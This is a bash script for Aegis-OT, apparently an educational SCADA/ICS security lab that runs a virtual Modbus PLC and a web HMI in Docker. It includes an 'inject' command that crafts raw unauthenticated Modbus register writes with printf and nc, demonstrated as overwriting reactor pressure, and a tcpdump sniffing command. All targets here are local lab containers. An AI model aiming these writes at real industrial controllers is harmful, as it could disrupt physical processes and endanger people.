#!/usr/bin/env bash
# ==============================================================================
# Project: Aegis-OT (SCADA/ICS Cybersecurity Lab)
# Organization: AcademiX
# Version: 0.1
# License: GNU General Public License v3.0 (GPL-3.0)
# ==============================================================================

set -e

VERSION="0.1"
NET_NAME="aegis_ot_net"
SUBNET="172.28.0.0/16"
PLC_NAME="aegis_plc"
PLC_IP="172.28.0.10"
HMI_NAME="aegis_hmi"
HMI_IP="172.28.0.20"
SCRIPT_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

banner() {
    echo -e "${CYAN}"
    echo "    ___               _            ____  ______"
    echo "   /   |  ___  ____ _(_)____      / __ \/_  __/"
    echo "  / /| | / _ \/ __ \`/ / ___/_____/ / / / / /   "
    echo " / ___ |/  __/ /_/ / (__  )_____/ /_/ / / /    "
    echo "/_/  |_|\___/\__, /_/____/      \____/ /_/     "
    echo "            /____/   v${VERSION} | by AcademiX (GPL-3.0)"
    echo -e "${NC}"
}

check_deps() {
    echo -e "${YELLOW}[*] Verificare dependențe de sistem...${NC}"
    for cmd in docker nc printf; do
        if ! command -v "$cmd" &> /dev/null; then
            echo -e "${RED}[!] Eroare: '$cmd' lipsește. Instalează-l înainte de a rula Aegis-OT.${NC}"
            exit 1
        fi
    done
    if ! docker info &> /dev/null; then
        echo -e "${RED}[!] Eroare: Docker nu rulează sau necesită permisiuni sudo.${NC}"
        exit 1
    fi
    echo -e "${GREEN}[✓] Sistem pregătit.${NC}"
}

install_lab() {
    banner
    check_deps

    echo -e "${YELLOW}[*] Configurare rețea izolată OT (${NET_NAME} -> ${SUBNET})...${NC}"
    docker network create --subnet=${SUBNET} ${NET_NAME} 2>/dev/null || true

    echo -e "${YELLOW}[*] Pornire PLC Virtual (Modbus TCP Server)...${NC}"
    docker rm -f ${PLC_NAME} 2>/dev/null || true
    docker run -d \
        --name ${PLC_NAME} \
        --network ${NET_NAME} \
        --ip ${PLC_IP} \
        -p 127.0.0.1:5020:5020 \
        oitc/modbus-server:latest > /dev/null

    echo -e "${YELLOW}[*] Pornire Interfață Web SCADA (FUXA HMI)...${NC}"
    docker rm -f ${HMI_NAME} 2>/dev/null || true
    docker run -d \
        --name ${HMI_NAME} \
        --network ${NET_NAME} \
        --ip ${HMI_IP} \
        -p 127.0.0.1:1881:1881 \
        frangoteam/fuxa:latest > /dev/null

    if [ -f "${SCRIPT_DIR}/config/fuxa-project.json" ]; then
        echo -e "${YELLOW}[*] Se așteaptă inițializarea FUXA (5s) pentru auto-configurare...${NC}"
        sleep 5
        docker cp "${SCRIPT_DIR}/config/fuxa-project.json" ${HMI_NAME}:/usr/src/app/FUXA/server/_appdata/project.json 2>/dev/null || true
        docker restart ${HMI_NAME} > /dev/null
        echo -e "${GREEN}[✓] Configurația PLC-ului a fost importată automat în HMI.${NC}"
    fi

    # Setăm valori inițiale normale în PLC (Presiune: 45 Bar, Temp: 60 C, Valvă: 0)
    sleep 2
    send_modbus 0 45 true
    send_modbus 1 60 true
    send_modbus 2 0 true

    echo -e "\n${GREEN}================================================================${NC}"
    echo -e "${GREEN}[✓] Aegis-OT v${VERSION} este ONLINE!${NC}"
    echo -e "${GREEN}================================================================${NC}"
    echo -e " -> ${CYAN}SCADA Web HMI:${NC}      http://localhost:1881"
    echo -e " -> ${CYAN}PLC Target IP:${NC}      ${PLC_IP}:5020 (Expus local pe 127.0.0.1:5020)"
    echo -e "\n${YELLOW}Registre preconfigurate:${NC}"
    echo -e " [Reg 0] Presiune Reactor  (Valoare inițială: 45)"
    echo -e " [Reg 1] Temperatură Miez  (Valoare inițială: 60)"
    echo -e " [Reg 2] Valvă Avarie      (Valoare inițială: 0)"
    echo -e "\n${YELLOW}Exemplu atac din terminal:${NC}"
    echo -e " ${CYAN}./aegis-ot.sh inject 0 999${NC}  (Suprascrie presiunea la 999 fără autentificare!)\n"
}

send_modbus() {
    local reg=${1:-0}
    local val=${2:-255}
    local silent=${3:-false}

    local hex_reg=$(printf "%04x" "$reg")
    local reg_b1=${hex_reg:0:2}
    local reg_b2=${hex_reg:2:2}

    local hex_val=$(printf "%04x" "$val")
    local val_b1=${hex_val:0:2}
    local val_b2=${hex_val:2:2}

    if [ "$silent" = false ]; then
        echo -e "${RED}[⚡] Atac Modbus TCP (Function Code 0x06 - Write Single Register)${NC}"
        echo -e "${YELLOW}[*] Țintă: 127.0.0.1:5020 | Registru: ${reg} (0x${hex_reg}) | Valoare: ${val} (0x${hex_val})${NC}"
    fi

    printf "\x00\x01\x00\x00\x00\x06\x01\x06\x${reg_b1}\x${reg_b2}\x${val_b1}\x${val_b2}" | nc -w 2 127.0.0.1 5020 > /dev/null

    if [ "$silent" = false ]; then
        if [ $? -eq 0 ]; then
            echo -e "${GREEN}[✓] Payload injectat cu succes! Verifică browserul.${NC}"
        else
            echo -e "${RED}[!] Eroare la conectare. Rulează './aegis-ot.sh status'.${NC}"
        fi
    fi
}

sniff_traffic() {
    banner
    if ! command -v tcpdump &> /dev/null; then
        echo -e "${RED}[!] 'tcpdump' nu este instalat. Instalează-l pentru a intercepta traficul OT.${NC}"
        exit 1
    fi
    echo -e "${YELLOW}[*] Interceptare trafic Modbus TCP în clar pe portul 5020 (Ctrl+C pentru oprire)...${NC}"
    sudo tcpdump -i any port 5020 -X -n
}

status_lab() {
    banner
    docker ps -a --filter "name=aegis_" --format "table {{.Names}}\t{{.Status}}\t{{.Ports}}"
}

destroy_lab() {
    banner
    echo -e "${RED}[!] Demontare laborator Aegis-OT...${NC}"
    docker rm -f ${PLC_NAME} ${HMI_NAME} 2>/dev/null || true
    docker network rm ${NET_NAME} 2>/dev/null || true
    echo -e "${GREEN}[✓] Toate resursele au fost șterse.${NC}"
}

case "$1" in
    install|start)
        install_lab
        ;;
    inject)
        send_modbus "$2" "$3" false
        ;;
    sniff)
        sniff_traffic
        ;;
    status)
        status_lab
        ;;
    destroy|clean)
        destroy_lab
        ;;
    *)
        banner
        echo "Utilizare: $0 {install|status|inject <reg> <val>|sniff|destroy}"
        echo ""
        echo "Comenzi disponibile:"
        echo "  install              Instalează rețeaua OT, PLC-ul și interfața Web SCADA"
        echo "  inject <reg> <val>   Injectează o valoare (0-65535) într-un registru Modbus"
        echo "  sniff                Interceptează pachetele Modbus necriptate (necesită tcpdump)"
        echo "  status               Afișează starea containerelor"
        echo "  destroy              Curăță complet mediul virtual"
        exit 1
        ;;
esac

